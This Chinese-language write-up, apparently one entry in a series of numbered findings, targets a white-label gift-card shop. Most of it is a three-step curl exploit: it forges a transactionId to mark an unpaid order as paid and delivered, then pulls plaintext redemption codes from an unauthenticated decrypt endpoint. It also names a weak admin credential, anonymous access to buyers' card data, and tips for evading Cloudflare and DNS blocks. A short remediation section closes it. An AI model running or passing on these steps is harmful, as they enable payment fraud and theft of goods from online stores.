# 系礼卡站（ENEBA 白牌发卡站）：匿名伪造 transactionId 置单已付 + reveal 代解密闭环

## 0. 本条覆盖的缺陷（与其他条目的分工）
- **核心（本条）**：`POST /api/checkout/pay` —— 支付验证形同虚设：匿名可调，不校验 transactionId 的真实性 / 签名 / 幂等来源，仅凭 orderId + 任意自造字符串即可把 PENDING 订单置为 DELIVERED 并触发自动发货。
- **配套（本条）**：`POST /api/vault/reveal` —— 服务端代解密仅以「订单已支付」为唯一门禁，不校验调用者身份 / 订单归属；已付订单直接返回明文兑换码 `plainCode`。
- 匿名读 stats（买家支付卡 PII）+ 匿名 `POST /api/admin/keys` 写库存 → K751
- `admin/admin8888` 弱凭据 → Bearer token 接管管理面 → K706
- 明文卡码真伪终裁（库内为自造/注入伪码，资金面零产出）→ K705

## 1. 前置条件
- 目标 `203.0.113.164:3000` 可达。域名 443 常被 RST、DNS 常被污染成 203.0.113.173（fake-ip），必须 `--noproxy '*'` 直连 `IP:port`，或经 `127.0.0.1:7891` 代理并带 `-H 'Host: target152.example.com'`。
- **无需任何账号 / 会话 / token**。
- 目标 sku 要有可用库存：先 `GET /api/products` 看，库存不足时建单回 400（超卖拒绝）。

## 2. 复现命令（三步闭环）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'
IP=203.0.113.164
B="http://$IP:3000"
H=(-A "$UA" --noproxy '*')
J=(-H 'Content-Type: application/json')

# 0) 看库存/选 sku
curl -s "${H[@]}" "$B/api/products" | python3 -m json.tool | head -50

# 1) 匿名建单（服务端定价并预分配库存 Key，订单为 PENDING）
curl -s "${H[@]}" "${J[@]}" -X POST "$B/api/checkout" \
 -d '{"email":"test@example.com","paymentMethod":"credit_card","items":[{"skuId":"gp-us-10","quantity":1}]}'
# → 200 {"success":true,"data":{"order":{"id":"ENB-XXXX","status":"PENDING","totalAmount":9.6,
# "items":[{"skuId":"gp-us-10","allocatedKeyIds":["KEY-..."]}]}}}

# 2) 伪造 transactionId 一步置付+自动发货（transactionId 为任意自造串，无真实支付、无签名）
curl -s "${H[@]}" "${J[@]}" -X POST "$B/api/checkout/pay" \
 -d '{"orderId":"ENB-XXXX","transactionId":"FORGE-<随机串>"}'
# → 200 {"success":true,"data":{"order":{...,"status":"DELIVERED","paidAt":"...","deliveredAt":"..."}}}

# 3) 代解密取明文（门禁 = 订单已支付）
curl -s "${H[@]}" "${J[@]}" -X POST "$B/api/vault/reveal" \
 -d '{"orderId":"ENB-XXXX"}'
# → 200 {"success":true,"data":{"keys":[{"keyId":"KEY-...","plainCode":"XXXXX-XXXXXXX"}]}}

# 4) 门禁口径负控：对未支付订单打 reveal
curl -s "${H[@]}" "${J[@]}" -X POST "$B/api/vault/reveal" -d '{"orderId":"<PENDING 单>"}'
# → 400 {"success":false,"error":{"message":"Order is not paid"}}
```

## 3. 判据
- 步骤 2 返回 `status=DELIVERED` 且 `deliveredAt` 非空、`paidAt` 被写入 → 伪造 txid 被服务端当作支付成功，**置付缺陷成立**。判据不看「返回 success」，看订单状态确实从 PENDING 迁到 DELIVERED 且库存 Key 进入已交付。
- 步骤 3 返回 `200 + data.keys[].plainCode` 明文 → 代解密门禁只认「已支付」，调用者身份/归属完全未校验。
- 步骤 4 未付单回 `Order is not paid`（HTTP 400）→ 反向确认门禁语义 = 仅「订单已支付」。
- 综合：匿名建单 → 伪造 txid 置付 → reveal 取明文，三步串成**零付款自动发货闭环**。

## 4. 失败 / 常见原因
- 步骤 1 回 400：sku 库存不足（换 sku 或先看 `/api/products`）；或商品不存在。
- 步骤 2 未迁 DELIVERED：核对 orderId 是否正确、订单是否仍为 PENDING；不同部署字段名可能略有差异（有的实现叫 `/api/orders/{id}/pay` 或需 `amount` 字段），先探 `/api/products` 与前端 JS 确认路由。
- 步骤 3 回 `Order is not paid`：订单状态仍是 PENDING（置付那步没成功），或 orderId 拼错/不存在。
- Cloudflare / 5xx：降频、换浏览器 UA；DNS fake-ip 时坚持 `--noproxy '*'` 或 `--resolve target152.example.com:3000:203.0.113.164`。
- **最大的误区**：reveal 拿到明文 ≠ 真实可兑资产。本站无真实上游货源，库内码为自造/注入伪码（K705 已三条铁证终裁），资金下发**零产出**。本闭环的证实价值在「支付验签缺失 + 代解密门禁设计缺陷」本身，不在资金到账。

## 5. 修复要点
- `/api/checkout/pay` 必须走支付网关回调验签：校验 transactionId 由真实支付渠道签发、验签、幂等（同一 txid 不可重复置付），禁止客户端直传自造 txid 置单。
- `/api/vault/reveal` 必须同时校验：调用者身份 + 订单归属（buyerId/session）+ 支付状态，三者缺一不可；解密应与交付流程绑定，不应对任意 orderId 开放为公共接口。
